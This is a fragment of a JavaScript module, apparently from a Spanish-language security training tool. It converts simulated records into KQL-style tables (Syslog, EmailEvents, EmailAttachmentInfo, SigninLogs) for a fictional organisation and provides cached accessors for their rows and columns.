  Syslog: { d: 'SSH, sudo y cuentas en web01', de: (f) => f.linux.map((r) => ({ ...base(r), Computer: r.host, Facility: r.process === 'CRON' ? 'cron' : 'authpriv', SeverityLevel: r.action === 'failure' ? 'warning' : 'info', ProcessName: r.process, SyslogMessage: r.message })) },
  EmailEvents: {
    d: 'Correos recibidos',
    de: (f) => f.correo.map((r) => ({ ...base(r), SenderFromAddress: r.sender, RecipientEmailAddress: r.recipient, Subject: r.subject, DeliveryAction: r.action === 'blocked' ? 'Blocked' : 'Delivered', AttachmentCount: r.attachment ? 1 : 0, AuthenticationDetails: `{"SPF":"${r.spf}"}` })),
  },
  EmailAttachmentInfo: { d: 'Adjuntos de los correos', de: (f) => f.correo.filter((r) => r.attachment).map((r) => ({ ...base(r), SenderFromAddress: r.sender, RecipientEmailAddress: r.recipient, FileName: r.attachment, FileType: r.attachment.split('.').at(-1) })) },
  SigninLogs: {
    d: 'Inicios de sesión en Entra ID',
    de: (f) => f.entra.map((r) => ({ ...base(r), UserPrincipalName: `${r.user}@quilla.example`, IPAddress: r.src_ip, Location: r.country, AppDisplayName: r.app, ResultType: r.code, ResultDescription: r.reason })),
  },
}

const cacheKql = {}
export const filasKql = (tabla) => (cacheKql[tabla] ??= tablas[tabla].de(registros()))
export const columnasKql = (tabla) => Object.keys(filasKql(tabla)[0])
